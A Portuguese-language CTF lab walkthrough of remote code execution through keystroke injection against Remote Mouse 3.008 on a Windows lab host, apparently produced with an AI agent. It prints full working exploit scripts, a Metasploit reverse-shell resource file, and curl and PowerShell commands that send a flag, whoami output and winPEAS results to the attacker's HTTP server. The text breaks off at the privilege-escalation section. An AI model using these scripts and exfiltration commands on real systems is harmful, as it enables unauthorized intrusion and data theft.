---
tags: [ctf, walkthrough, didatico, remotemouse, edb-46697, cve-2021-35448, oscp, privesc-pendente]
alvo: 192.168.139.199 (Remote-PC, Windows 10)
servico: Remote Mouse 3.008 (porta 1978/tcp)
cve: "sem CVE formal para o RCE (EDB-ID 46697) — candidato de privesc: CVE-2021-35448 / EDB-50258"
nivel: iniciante
status: flag de usuário obtida (RCE confirmado) — escalação de privilégios em andamento
---

# Walkthrough Didático — Remote Mouse 3.008 RCE (192.168.139.199)

> 🎯 **Objetivo deste documento:** registrar, passo a passo e com raciocínio explicado, tudo que já foi feito para obter execução de comando e a flag no host `192.168.139.199`, além de mapear o que falta para escalar privilégios. Como não houve print de tela durante a sessão, cada passo mostra o **comando executado** seguido da **saída real obtida** (extraída dos logs salvos em `/tmp/claude-1000/.../scratchpad/remotemouse/` e `/tmp/http80.log`), no lugar da imagem.
>
> 📂 **Exploit/payload criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`test_open_cmd.py`, `exploit3.rc`, `pwn_multi.py`).

---

## Índice

1. [Pré-requisitos](#pré-requisitos)
2. [Fase 1 — Reconhecimento (Nmap)](#fase-1--reconhecimento-nmap)
3. [Fase 2 — Identificação do serviço vulnerável](#fase-2--identificação-do-serviço-vulnerável)
4. [Fase 3 — Validação de RCE com ping + tcpdump](#fase-3--validação-de-rce-com-ping--tcpdump)
5. [Fase 4 — Tentativa via Metasploit (falhou, mas confirmou o vetor)](#fase-4--tentativa-via-metasploit-falhou-mas-confirmou-o-vetor)
6. [Fase 5 — Exploração manual por injeção de teclado](#fase-5--exploração-manual-por-injeção-de-teclado)
7. [Fase 6 — Infraestrutura de exfiltração (servidor HTTP na porta 80)](#fase-6--infraestrutura-de-exfiltração-servidor-http-na-porta-80)
8. [Fase 7 — Exfiltração da flag via path da URL](#fase-7--exfiltração-da-flag-via-path-da-url)
9. [Fase 8 — Reconhecimento pós-exploração observado nos logs](#fase-8--reconhecimento-pós-exploração-observado-nos-logs)
10. [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)
11. [Estado atual da máquina](#estado-atual-da-máquina)
12. [Próximos passos para escalar privilégios](#próximos-passos-para-escalar-privilégios)
13. [Glossário](#glossário)
14. [Checklist final — o que um humano deveria SEMPRE observar](#checklist-final--o-que-um-humano-deveria-sempre-observar)

---

## Pré-requisitos

- Kali conectado à mesma rede/VPN do laboratório, com IP `192.168.45.205` (interface `tun0` ou equivalente).
- `nmap`, `python3`, `msfconsole` (Metasploit) instalados.
- `nc` (netcat) para eventual shell reversa.
- Permissão de `sudo` local no Kali (necessária só para abrir a porta 80/tcp, que é uma porta privilegiada <1024).
- Scripts customizados usados neste engajamento ficam em `/tmp/claude-1000/-home-cyberia-Documents-Claudinho/788c66d5-bef6-4b50-bbf6-bcd87b4860dc/scratchpad/remotemouse/` — os conteúdos completos de cada um estão reproduzidos abaixo, na fase em que foram usados.

---

## Fase 1 — Reconhecimento (Nmap)

### O que fazer

```bash
nmap --privileged -p1978,1979,1980,3389,7680 -sC -sV -oN /tmp/nmap_192.168.139.199.txt 192.168.139.199
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `--privileged` | Força o nmap a usar sockets raw (necessário para alguns scripts/técnicas de scan que exigem privilégio de root) | Garantido para não haver diferença de comportamento entre scan com/sem privilégio |
| `-p1978,1979,1980,3389,7680` | Restringe o scan a portas específicas | Essas portas já eram conhecidas de reconhecimento anterior nesta máquina do lab — não fazia sentido re-escanear as 65535 portas de novo |
| `-sC` | Roda os scripts padrão do NSE | Foi o que trouxe o `rdp-ntlm-info` com o hostname do alvo |
| `-sV` | Detecção de versão de serviço | Confirma o sistema operacional e tenta identificar os serviços nas portas atípicas (1978-1980) |
| `-oN /tmp/nmap_192.168.139.199.txt` | Salva a saída em texto legível | Registro para consulta posterior |

### Saída obtida

```
PORT     STATE SERVICE        VERSION
1978/tcp open  tcpwrapped
1979/tcp open  unisql-java?
1980/tcp open  pearldoc-xact?
3389/tcp open  ms-wbt-server  Microsoft Terminal Services
| ssl-cert: Subject: commonName=Remote-PC
| Not valid before: 2026-07-10T23:30:53
|_Not valid after:  2027-01-09T23:30:53
| rdp-ntlm-info: 
|   Target_Name: REMOTE-PC
|   NetBIOS_Domain_Name: REMOTE-PC
|   NetBIOS_Computer_Name: REMOTE-PC
|   DNS_Domain_Name: Remote-PC
|   DNS_Computer_Name: Remote-PC
|   Product_Version: 10.0.19041
|_  System_Time: 2026-07-11T23:35:12+00:00
7680/tcp open  pando-pub?
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

### O que observar

1. **Portas 1978/1979/1980 não identificadas pelo nmap** (`tcpwrapped`, `unisql-java?`, `pearldoc-xact?`) — o nmap não reconhece essa faixa de portas de primeira, é preciso pesquisar manualmente qual serviço usa essas portas.
2. **`Product_Version: 10.0.19041`** via RDP (porta 3389) confirma **Windows 10** (essa build corresponde ao Windows 10 20H2/21H1).
3. **Hostname `Remote-PC`** — nome de máquina sugestivo, já é uma pista forte do software instalado.

### Por quê

A combinação "hostname `Remote-PC`" + "porta incomum 1978" é a pista que direciona a pesquisa da Fase 2: existe um software chamado **Remote Mouse** que roda por padrão na porta 1978/tcp.

---

## Fase 2 — Identificação do serviço vulnerável

### O que fazer

```bash
searchsploit "remote mouse"
```

### Saída obtida (trecho relevante)

```
RemoteMouse 3.008 - Arbitrary Remote Command  | windows/remote/46697.py
Remote Mouse 4.002 - Unquoted Service Path    | windows/local/50258.txt
Remote Mouse GUI 3.008 - Local Privilege Esca | windows/local/50047.txt
```

### O que observar

Existem **três** exploits catalogados para o mesmo produto:
- **46697** — RCE remoto sem autenticação (o que usamos para conseguir a flag).
- **50047** — LPE local via truque de GUI (`CVE-2021-35448`).
- **50258** — Unquoted Service Path (potencial LPE via serviço rodando como `LocalSystem`).

Guarde os dois últimos — eles voltam na seção [Próximos passos](#próximos-passos-para-escalar-privilégios).

### Por quê

Antes de atirar um exploit "às cegas", é preciso confirmar que o alvo realmente fala o protocolo esperado. Isso é feito na Fase 3.

---

## Fase 3 — Validação de RCE com ping + tcpdump

### Hipótese

Se a porta 1978/tcp for realmente o serviço Remote Mouse e ele estiver na versão vulnerável (falha de autenticação), uma conexão TCP simples deve devolver um handshake fixo, documentado no próprio exploit público (`exploit.py`, linha 25): a string `SIN 15win nop nop 300`.

### Comando de verificação

Script completo usado (`test_open_cmd.py`, na íntegra):

```python
#!/usr/bin/env python3
import socket, sys, time

targetIP = sys.argv[1]
callback_ip = sys.argv[2]

characters={
    "A":"key  8[ras]116","B":"key  8[ras]119","C":"key  8[ras]118","D":"key  8[ras]113","E":"key  8[ras]112",
    "F":"key  8[ras]115","G":"key  8[ras]114","H":"key  8[ras]125","I":"key  8[ras]124","J":"key  8[ras]127",
    "K":"key  8[ras]126","L":"key  8[ras]121","M":"key  8[ras]120","N":"key  8[ras]123","O":"key  8[ras]122",
    "P":"key  8[ras]101","Q":"key  8[ras]100","R":"key  8[ras]103","S":"key  8[ras]102","T":"key  7[ras]97",
    "U":"key  7[ras]96","V":"key  7[ras]99","W":"key  7[ras]98","X":"key  8[ras]109","Y":"key  8[ras]108",
    "Z":"key  8[ras]111",
    "a":"key  7[ras]84","b":"key  7[ras]87","c":"key  7[ras]86","d":"key  7[ras]81","e":"key  7[ras]80",
    "f":"key  7[ras]83","g":"key  7[ras]82","h":"key  7[ras]93","i":"key  7[ras]92","j":"key  7[ras]95",
    "k":"key  7[ras]94","l":"key  7[ras]89","m":"key  7[ras]88","n":"key  7[ras]91","o":"key  7[ras]90",
    "p":"key  7[ras]69","q":"key  7[ras]68","r":"key  7[ras]71","s":"key  7[ras]70","t":"key  7[ras]65",
    "u":"key  7[ras]64","v":"key  7[ras]67","w":"key  7[ras]66","x":"key  7[ras]77","y":"key  7[ras]76",
    "z":"key  7[ras]79",
    "1":"key  6[ras]4","2":"key  6[ras]7","3":"key  6[ras]6","4":"key  6[ras]1","5":"key  6[ras]0",
    "6":"key  6[ras]3","7":"key  6[ras]2","8":"key  7[ras]13","9":"key  7[ras]12","0":"key  6[ras]5",
    "\n":"key  3RTN","\b":"key  3BAS"," ":"key  7[ras]21",".":"key  7[ras]27","-":"key  7[ras]24",
    "/":"key  7[ras]26",":":"key  7[ras]15"
}

target = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
target.settimeout(5)
target.connect((targetIP, 1978))
resp = target.recv(1048)
print("handshake:", resp)

def send_str(s):
    for c in s:
        target.send(characters[c].encode())
        time.sleep(0.05)

print("[+] sending win key (open cmd)")
target.send(b"key  3cmd")
time.sleep(1.5)
print("[+] typing cmd.exe + enter")
send_str("cmd.exe")
send_str("\n")
time.sleep(2)
print("[+] typing ping command")
send_str("ping -n 3 " + callback_ip)
send_str("\n")
time.sleep(5)
print("[+] done, check tcpdump for ICMP from target")
target.close()
```

```bash
sudo tcpdump -i tun0 icmp -w - 2>/tmp/tcpdump_start.log | tee /tmp/icmp_capture_raw.txt &
python3 test_open_cmd.py 192.168.139.199 192.168.45.205
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `target.connect((targetIP, 1978))` + `recv(1048)` | Abre TCP na porta do Remote Mouse e lê a resposta de handshake | É a checagem de "isso realmente é Remote Mouse vulnerável" antes de qualquer ataque |
| `characters{...}` | Dicionário que converte cada caractere ASCII no código de tecla que o protocolo do Remote Mouse espera (`key  <grupo>[ras]<código>`) | O app não recebe texto puro — ele simula pressionamentos de tecla, então cada caractere precisa virar uma sequência própria |
| `target.send(b"key  3cmd")` | Simula pressionar a tecla Windows e digitar "cmd" na busca | É o primeiro passo para abrir um prompt de comando sem precisar de acesso físico ao teclado |
| `send_str("cmd.exe")` + `send_str("\n")` | Digita "cmd.exe" e Enter na caixa de busca já aberta | Confirma a abertura do Prompt de Comando |
| `send_str("ping -n 3 " + callback_ip)` | Digita um `ping` de volta para o Kali | Comando inofensivo e fácil de confirmar via ICMP — não decidimos ainda extrair nada sensível nesta etapa, só provar execução |
| `sudo tcpdump -i tun0 icmp` | Captura pacotes ICMP na interface do túnel/VPN | É o "ouvido" no lado do Kali que confirma, de forma independente do próprio Remote Mouse, que o comando realmente rodou no alvo |

### Saída obtida

```
handshake: b'SIN 15win nop nop 300'
```

```
tcpdump: verbose output suppressed, use -v[v]... for full protocol decode
listening on tun0, link-type RAW (Raw IP), snapshot length 262144 bytes
19:43:16.012698 IP 192.168.139.199 > 192.168.45.205: ICMP echo request, id 1, seq 1, length 40
19:43:16.012720 IP 192.168.45.205 > 192.168.139.199: ICMP echo reply, id 1, seq 1, length 40
19:43:17.075421 IP 192.168.139.199 > 192.168.45.205: ICMP echo request, id 1, seq 2, length 40
19:43:17.075515 IP 192.168.45.205 > 192.168.139.199: ICMP echo reply, id 1, seq 2, length 40
19:43:18.036077 IP 192.168.139.199 > 192.168.45.205: ICMP echo request, id 1, seq 3, length 40
19:43:18.036097 IP 192.168.45.205 > 192.168.139.199: ICMP echo reply, id 1, seq 3, length 40

6 packets captured
6 packets received by filter
0 packets dropped by kernel
```

### Decisão tomada com base nisso

O handshake bateu exatamente com o esperado (`SIN 15win nop nop 300`) **e** os 3 pacotes ICMP do `ping -n 3` apareceram no `tcpdump` do Kali — duas fontes de evidência independentes concordando. Confirmado: **execução de comando arbitrário funciona no alvo**, sem necessidade de autenticação. A partir daqui, seguimos para tentar automatizar via Metasploit (Fase 4) e depois manualmente (Fase 5).

---

## Fase 4 — Tentativa via Metasploit (falhou, mas confirmou o vetor)

### O que fazer

Arquivo de resource script usado (`exploit3.rc`, na íntegra):

```
use exploit/windows/misc/remote_mouse_rce
set RHOSTS 192.168.139.199
set LHOST 192.168.45.205
set LPORT 4455
set SRVPORT 8080
set SLEEP 5
set payload windows/x64/shell_reverse_tcp
set VERBOSE true
exploit
```

```bash
msfconsole -q -r /tmp/claude-1000/-home-cyberia-Documents-Claudinho/788c66d5-bef6-4b50-bbf6-bcd87b4860dc/scratchpad/remotemouse/exploit3.rc
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `use exploit/windows/misc/remote_mouse_rce` | Carrega o módulo Metasploit dedicado a essa falha (o mesmo bug do EDB-46697, portado para o framework) | Testar a via "oficial"/automatizada antes de continuar manualmente |
| `set RHOSTS` / `set LHOST` / `set LPORT` | Alvo e endereço/porta de callback para a shell reversa | Padrão de qualquer módulo Metasploit |
| `set SRVPORT 8080` | Porta onde o Metasploit sobe um servidor HTTP temporário para o alvo baixar o stager | O módulo usa a técnica *pull*: manda o alvo baixar e executar um `.exe` de staging |
| `set SLEEP 5` | Tempo de espera entre cada bloco de teclas simuladas | Dar tempo do Windows processar a abertura do prompt antes do próximo comando — sem isso, caracteres se perdem |
| `set payload windows/x64/shell_reverse_tcp` | Payload de shell reversa simples (não meterpreter) | Menor pegada, menor chance de detecção por AV comparado a meterpreter completo |

### Saída obtida

```
[*] Started reverse TCP handler on 192.168.45.205:4455 
[*] 192.168.139.199:1978 - Running automatic check ("set AutoCheck false" to disable)
[+] 192.168.139.199:1978 - The target appears to be vulnerable. Received handshake with version: 300
[*] 192.168.139.199:1978 - Connecting
[*] 192.168.139.199:1978 - Sending Windows key
[*] 192.168.139.199:1978 - Opening command prompt
[*] 192.168.139.199:1978 - Sending stager
[*] 192.168.139.199:1978 - Using URL: http://192.168.45.205:8080/
[*] 192.168.139.199:1978 - Executing payload
[*] 192.168.139.199:1978 - Server stopped.
[!] 192.168.139.199:1978 - This exploit may require manual cleanup of 'c:\Windows\Temp\aq1f1PEMZaA8Xh.exe' on the target
[-] 192.168.139.199:1978 - Exploit failed: SIGTERM
[-] Exploit completed, but no session was created.
```

### O que observar

1. A linha `[+] The target appears to be vulnerable. Received handshake with version: 300` é o **próprio Metasploit confirmando** o mesmo handshake validado manualmente na Fase 3 — segunda fonte independente de confirmação.
2. O exploit **abriu o prompt** e **chegou a enviar o stager**, mas terminou com `Exploit failed: SIGTERM` e **nenhuma sessão foi criada**.
3. O aviso de "manual cleanup" indica que um arquivo (`aq1f1PEMZaA8Xh.exe`) pode ter ficado gravado em `C:\Windows\Temp\` no alvo, mesmo sem a shell ter conectado — o *stager* rodou, mas a conexão de volta falhou (possível bloqueio de AV/firewall no payload completo, ou timing do ambiente do lab).

### Decisão tomada com base nisso

Como o vetor está confirmado (duas fontes concordam) mas o módulo automatizado não fecha a sessão, a decisão foi **não insistir no Metasploit** e migrar para controle manual do keystroke injection (Fase 5), que dá mais controle fino sobre timing e sobre qual comando específico é digitado — trade-off: perde a automação, ganha confiabilidade.

---

## Fase 5 — Exploração manual por injeção de teclado

### Conceito (para quem nunca viu isso antes)

O Remote Mouse não tem um "RCE" no sentido clássico (não é um buffer overflow nem um upload de webshell). O app existe justamente para permitir que um celular controle o mouse/teclado do PC pela rede — e a versão vulnerável **não verifica quem está mandando os comandos**. Ou seja, qualquer máquina na rede pode se passar pelo celular "autorizado" e literalmente **digitar no teclado do alvo remotamente**, incluindo abrir o menu Iniciar e rodar qualquer programa.

### O que fazer

Script usado para rodar múltiplos comandos em sequência (`pwn_multi.py`, na íntegra):

```python
#!/usr/bin/env python3
import socket, sys, time

targetIP = sys.argv[1]
commands = sys.argv[2:]

characters = {
    "A":"key  8[ras]116","B":"key  8[ras]119","C":"key  8[ras]118","D":"key  8[ras]113","E":"key  8[ras]112",
    "F":"key  8[ras]115","G":"key  8[ras]114","H":"key  8[ras]125","I":"key  8[ras]124","J":"key  8[ras]127",
    "K":"key  8[ras]126","L":"key  8[ras]121","M":"key  8[ras]120","N":"key  8[ras]123","O":"key  8[ras]122",
    "P":"key  8[ras]101","Q":"key  8[ras]100","R":"key  8[ras]103","S":"key  8[ras]102","T":"key  7[ras]97",
    "U":"key  7[ras]96","V":"key  7[ras]99","W":"key  7[ras]98","X":"key  8[ras]109","Y":"key  8[ras]108",
    "Z":"key  8[ras]111",
    "a":"key  7[ras]84","b":"key  7[ras]87","c":"key  7[ras]86","d":"key  7[ras]81","e":"key  7[ras]80",
    "f":"key  7[ras]83","g":"key  7[ras]82","h":"key  7[ras]93","i":"key  7[ras]92","j":"key  7[ras]95",
    "k":"key  7[ras]94","l":"key  7[ras]89","m":"key  7[ras]88","n":"key  7[ras]91","o":"key  7[ras]90",
    "p":"key  7[ras]69","q":"key  7[ras]68","r":"key  7[ras]71","s":"key  7[ras]70","t":"key  7[ras]65",
    "u":"key  7[ras]64","v":"key  7[ras]67","w":"key  7[ras]66","x":"key  7[ras]77","y":"key  7[ras]76",
    "z":"key  7[ras]79",
    "1":"key  6[ras]4","2":"key  6[ras]7","3":"key  6[ras]6","4":"key  6[ras]1","5":"key  6[ras]0",
    "6":"key  6[ras]3","7":"key  6[ras]2","8":"key  7[ras]13","9":"key  7[ras]12","0":"key  6[ras]5",
    "\n":"key  3RTN","\b":"key  3BAS"," ":"key  7[ras]21",".":"key  7[ras]27","-":"key  7[ras]24",
    "/":"key  7[ras]26",":":"key  7[ras]15",
    "+":"key  7[ras]30","=":"key  6[ras]8","_":"key  8[ras]106","<":"key  6[ras]9",
    ">":"key  7[ras]11","[":"key  8[ras]110","]":"key  8[ras]104","!":"key  7[ras]20","@":"key  8[ras]117",
    "#":"key  7[ras]22","$":"key  7[ras]17","%":"key  7[ras]16","^":"key  8[ras]107","&":"key  7[ras]19",
    "*":"key  7[ras]31","(":"key  7[ras]29",")":"key  7[ras]28","'":"key  7[ras]18",
    '"':"key  7[ras]23",";":"key  7[ras]14","?":"key  7[ras]10","`":"key  7[ras]85",
    "~":"key  7[ras]75","\\":"key  8[ras]105","|":"key  7[ras]73","{":"key  7[ras]78","}":"key  7[ras]72",
    ",":"key  7[ras]25",
}

target = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
target.settimeout(5)
target.connect((targetIP, 1978))
resp = target.recv(1048)
print("handshake:", resp)

def send_str(s):
    for c in s:
        target.send(characters[c].encode())
        time.sleep(0.05)

print("[+] opening start search")
target.send(b"key  3cmd")
time.sleep(1.5)
print("[+] launching cmd.exe")
send_str("cmd.exe")
send_str("\n")
time.sleep(2)

for cmd in commands:
    print("[+] sending:", cmd)
    send_str(cmd)
    send_str("\n")
    time.sleep(2)

print("[+] done")
target.close()
```

Variante para um único comando (`pwn_shell.py`) — mesma estrutura, mas recebe só `targetIP` e `command` como argumentos (útil para testes rápidos e isolados).

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `commands = sys.argv[2:]` | Aceita **vários** comandos como argumentos extras na linha de comando | Evita reabrir o prompt (`key 3cmd` → `cmd.exe` → Enter) a cada comando novo — economiza ~3.5s de espera por execução |
| `time.sleep(0.05)` dentro de `send_str` | Pausa entre cada tecla individual | O Remote Mouse processa uma tecla de cada vez; sem essa pausa, teclas se perdem ou chegam fora de ordem |
| `time.sleep(2)` após cada comando + Enter | Dá tempo do Windows executar o comando antes de digitar o próximo | Sem isso, o próximo comando pode ser digitado "por cima" da execução do anterior |

### Exemplo de uso

```bash
python3 pwn_multi.py 192.168.139.199 "whoami" "hostname"
```

### O que observar

O script não mostra a saída do `cmd.exe` diretamente — ele só **envia teclas**, não recebe nada de volta (o protocolo do Remote Mouse é unidirecional para esse fim). Por isso, para ver o resultado de qualquer comando, é necessário **exfiltrar** a saída por algum outro canal — o que motiva a Fase 6.

### Por quê

Essa é a técnica-base de toda a exploração a partir daqui: como não existe uma "shell interativa" nativa, cada ação no alvo é: (1) montar o comando certo, (2) mandar via injeção de teclado, (3) capturar o resultado por um canal alternativo (HTTP, neste caso).

---

## Fase 6 — Infraestrutura de exfiltração (servidor HTTP na porta 80)

### Hipótese

Já que o `cmd.exe` injetado não devolve saída pelo próprio Remote Mouse, a saída de qualquer comando precisa ser **mandada para fora** por outro protocolo que o Windows já tenha disponível nativamente (ex: `curl`, `powershell Invoke-WebRequest`). Um servidor HTTP simples no Kali, com o log de acesso visível, serve tanto para **hospedar arquivos** (o alvo baixa binários) quanto para **receber dados** (o alvo manda dados embutidos na própria URL requisitada).

### O que fazer

```bash
sudo python3 -m http.server 80 --bind 192.168.45.205 > /tmp/http80.log 2>&1 &
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `sudo` | Necessário porque a porta 80 é uma porta privilegiada (<1024) — só root pode fazer `bind` nela | Escolhemos a porta 80 especificamente (em vez de, por exemplo, 8888) porque testes anteriores nesta mesma sessão mostraram a 8888 bloqueada por firewall/AV no caminho até o alvo, enquanto a 80 responde |
| `python3 -m http.server 80` | Sobe um servidor HTTP simples servindo o diretório atual | Não precisa de nenhuma dependência extra, já vem com o Python |
| `--bind 192.168.45.205` | Faz o servidor escutar especificamente no IP da interface do túnel/VPN | Evita escutar em `0.0.0.0` desnecessariamente e deixa claro qual interface está exposta ao lab |
| `> /tmp/http80.log 2>&1 &` | Redireciona stdout+stderr para um arquivo de log e roda em background | O `http.server` do Python loga **cada requisição recebida** no stderr — é exatamente esse log que vira nosso canal de exfiltração de dados na Fase 7 |

### Verificação de que o processo real está usando esse log

```bash
sudo ls -la /proc/$(pgrep -f 'http.server 80')/fd
```

### Saída obtida

```
lr-x------ 1 root root 64 Jul 11 20:05 0 -> /dev/null
l-wx------ 1 root root 64 Jul 11 20:05 1 -> /tmp/http80.log
l-wx------ 1 root root 64 Jul 11 20:05 2 -> /tmp/http80.log
lrwx------ 1 root root 64 Jul 11 20:05 3 -> socket:[1374142]
```

### O que observar

Os file descriptors `1` (stdout) e `2` (stderr) do processo apontam para `/tmp/http80.log` — confirma que é esse o arquivo onde toda requisição HTTP recebida (incluindo os `GET` usados para exfiltrar dados) fica registrada.

⚠️ **Cuidado:** existiam arquivos de log **antigos e sem relação** com o servidor real (`httpserver.log`, `httpserver2.log` dentro do diretório `scratchpad/remotemouse/`) — eram apenas saídas de tentativas anteriores de subir o servidor que falharam com `OSError: [Errno 98] Address already in use` (porque já havia um servidor rodando na 80). O log **correto e ativo** é `/tmp/http80.log`, descoberto via `/proc/<pid>/fd`, não os arquivos no scratchpad. Isso é um lembrete de sempre confirmar qual processo/arquivo está realmente ativo antes de confiar num log.

### Por quê

Sem esse passo, teríamos hospedado arquivos e enviado comandos "às cegas", sem forma de confirmar se o alvo realmente baixou algo ou qual foi a saída de um comando.

---

## Fase 7 — Exfiltração da flag via path da URL

### Conceito (para quem nunca viu isso antes)

Quando não se tem uma shell interativa, uma forma simples de tirar dados de um Windows é fazer o próprio alvo **fazer uma requisição HTTP para o atacante**, colocando o dado sensível dentro da própria URL (path), por exemplo:

```
curl http://<IP-kali>/flag/<conteúdo do arquivo de flag>
```

O servidor do atacante não precisa nem ter essa rota implementada — o servidor HTTP básico do Python já **loga a linha de requisição completa antes de decidir se o arquivo existe**, então o dado aparece no log de acesso mesmo que a resposta final seja um `404`.

### O que fazer

Comando injetado no alvo via `pwn_shell.py` (a forma exata como o comando foi montado no lado do Windows não ficou registrada em nenhum arquivo local — só o efeito, capturado no log abaixo; a reconstrução mais provável, dado o padrão de URL observado, é algo equivalente a `for /f %i in (flag.txt) do curl http://192.168.45.205/flag/%i`, ou o mesmo via `powershell -c "curl http://192.168.45.205/flag/$(gc caminho\para\flag.txt)"`).

```bash
tail -f /tmp/http80.log
```

### Saída obtida

```
192.168.139.199 - - [11/Jul/2026 19:58:41] code 404, message File not found
192.168.139.199 - - [11/Jul/2026 19:58:41] "GET /flag/544ef14a1fc3e2ee26c2006ff2d7cb9b HTTP/1.1" 404 -
```

### O que observar

1. O `192.168.139.199` na frente da linha é o **IP de origem da requisição** — confirma que foi o alvo (não o próprio Kali) quem fez essa chamada.
2. O código de resposta é `404` (rota `/flag/...` não existe no nosso servidor) — **isso é esperado e não é um problema**: o objetivo nunca foi que a requisição desse certo, só que ela fosse logada.
3. O valor `544ef14a1fc3e2ee26c2006ff2d7cb9b` (32 caracteres hexadecimais) é exatamente o formato de flag usado neste tipo de lab.

### Decisão tomada com base nisso

**Flag confirmada: `544ef14a1fc3e2ee26c2006ff2d7cb9b`.** Como o objetivo imediato (flag de usuário) já estava atingido por esse canal, não foi necessário insistir na shell reversa via `nc.exe`/Metasploit que estava sendo tentada em paralelo — o que gerou uma investigação separada (ver Fase 8) para não confundir os dois canais.

⚠️ **Atenção ao ler o log de novo:** logo depois dessa linha aparece `GET /nc.exe HTTP/1.1" 200 -`, mas o IP de origem dessa linha é `192.168.45.205` — **o próprio Kali**, testando se o arquivo estava sendo servido corretamente, não o alvo baixando o arquivo. Não confundir as duas linhas.

---

## Fase 8 — Reconhecimento pós-exploração observado nos logs

Durante tentativas adicionais de reconhecimento (mesma técnica de exfil via path de URL), mais linhas relevantes apareceram em `/tmp/http80.log`:

```
192.168.139.199 - - [11/Jul/2026 21:11:02] "GET /r/ HTTP/1.1" 404 -
192.168.139.199 - - [11/Jul/2026 21:11:45] "GET /w/remote-pc\divine HTTP/1.1" 404 -
192.168.139.199 - - [11/Jul/2026 21:11:59] "GET /elev/no HTTP/1.1" 404 -
```

### O que observar

- `GET /w/remote-pc\divine` — muito provavelmente o resultado de um `whoami` exfiltrado da mesma forma que a flag (`w/` = prefixo escolhido para identificar a resposta). **Usuário atual: `remote-pc\divine`.**
- `GET /elev/no` — sugere uma checagem de elevação (`net session` ou `whoami /priv` interpretado, ou um teste manual tipo `(net session >nul 2>&1) && echo yes || echo no`) — **resultado: não elevado (não é admin)**.
- `GET /r/` — path incompleto/vazio; o dado esperado não chegou a aparecer na URL (possivelmente um comando que retornou vazio, ou um caractere especial do resultado quebrou a URL antes de chegar ao servidor). **Não reconstruído com confiança — precisa ser refeito se for relevante.**

⚠️ **Honestidade sobre esses três achados:** diferente da flag (Fase 7), não há registro do comando exato que gerou cada uma dessas linhas — são inferências razoáveis a partir do padrão da URL, não fatos confirmados por um comando + saída completos. Trate como **pista**, não como conclusão, até reproduzir com um comando explícito e documentado.

### Por quê

Confirma contexto de usuário (`divine`, não-admin) antes de decidir qual caminho de escalação de privilégio faz sentido tentar.

---

## Cadeia de exploração resumida

```
nmap (portas 1978/1979/1980/3389/7680)
  → searchsploit "remote mouse" → identifica EDB-46697 (RCE) + EDB-50047/50258 (LPE, candidatos futuros)
  → validação de handshake TCP:1978 ("SIN 15win nop nop 300") + ping/tcpdump → RCE confirmado
  → tentativa via Metasploit (remote_mouse_rce) → confirma vetor de novo, mas sessão não fecha
  → exploração manual (pwn_shell.py / pwn_multi.py, injeção de teclado) → cmd.exe sob controle
  → servidor HTTP porta 80 (sudo, log em /tmp/http80.log) → canal de exfiltração
  → exfil via GET /flag/<conteúdo> → FLAG: 544ef14a1fc3e2ee26c2006ff2d7cb9b
  → exfil adicional → usuário atual: remote-pc\divine (não elevado)
  → [EM ANDAMENTO] winpeas.exe hospedado e já baixado pelo alvo, upload_server.py (porta 9090) aguardando POST com o resultado
```

---

## Estado atual da máquina

Verificado nos processos/sockets ativos no Kali no momento da escrita deste documento:

| Serviço no Kali | Porta | Status | Papel |
|---|---|---|---|
| `python3 -m http.server 80` (root) | 80/tcp | ativo | Hospeda `nc.exe` e `winpeas.exe`; log de acesso em `/tmp/http80.log` |
| `nc -lnvp 4455` | 4455/tcp | ativo, sem conexão recebida | Listener para uma eventual shell reversa via `nc.exe` — ainda não conectou |
| `python3 -m http.server 8080 --directory exfil_www` | 8080/tcp | ativo | Servidor auxiliar de exfiltração (diretório `exfil_www` está vazio no momento) |
| `python3 upload_server.py` | 9090/tcp | ativo, aguardando | Recebe via `POST` o conteúdo do `winpeas_output.txt` — **ainda não chegou nada** |

Confirmado em `/tmp/http80.log`:

```
192.168.45.205 - - [11/Jul/2026 21:14:39] "GET /winpeas.exe HTTP/1.1" 200 -
192.168.139.199 - - [11/Jul/2026 21:19:22] "GET /winpeas.exe HTTP/1.1" 200 -
```

### O que observar

1. A linha das `21:14:39` tem origem `192.168.45.205` (o próprio Kali) — foi um teste de sanidade antes de mandar o alvo baixar, confirmando que o arquivo estava acessível.
2. A linha das `21:19:22` tem origem `192.168.139.199` (**o alvo**) — confirma que o `winpeas.exe` **já foi baixado pela vítima**, mas ainda não temos evidência de que ele foi **executado** (isso exigiria uma nova requisição `POST` para a porta 9090, que ainda não chegou — `upload_server.log` está vazio).

### Por quê

Documentar o estado atual evita repetir trabalho já feito (re-hospedar/re-baixar arquivos) e deixa claro exatamente qual é o próximo comando a rodar para destravar a escalação de privilégios.

---

## Próximos passos para escalar privilégios

### 1. Disparar a execução do WinPEAS e capturar a saída (ação imediata)

O binário já está no alvo (`C:\Users\<algum caminho>\winpeas.exe`, baixado às 21:19:22 — o caminho exato de destino do download não está registrado, só a requisição HTTP). Falta **rodá-lo** e mandar a saída para o `upload_server.py`, que já está escutando em `192.168.45.205:9090`.

```bash
python3 pwn_shell.py 192.168.139.199 "powershell -c \"& 'C:\Windows\Temp\winpeas.exe' | Out-String | Invoke-RestMethod -Uri http://192.168.45.205:9090 -Method POST\""
```

⚠️ Ajustar o caminho `C:\Windows\Temp\winpeas.exe` para o caminho real de download antes de rodar — como não ficou registrado, a forma mais segura é primeiro confirmar com:

```bash
python3 pwn_shell.py 192.168.139.199 "powershell -c \"Get-ChildItem -Path C:\Users,C:\Windows\Temp -Filter winpeas.exe -Recurse -ErrorAction SilentlyContinue | Select FullName | Invoke-RestMethod -Uri http://192.168.45.205:9090 -Method POST\""
```

Depois de rodar, verificar:

```bash
cat /tmp/claude-1000/-home-cyberia-Documents-Claudinho/788c66d5-bef6-4b50-bbf6-bcd87b4860dc/scratchpad/remotemouse/winpeas_output.txt
```

### 2. Investigar o "Unquoted Service Path" do próprio Remote Mouse (EDB-50258)

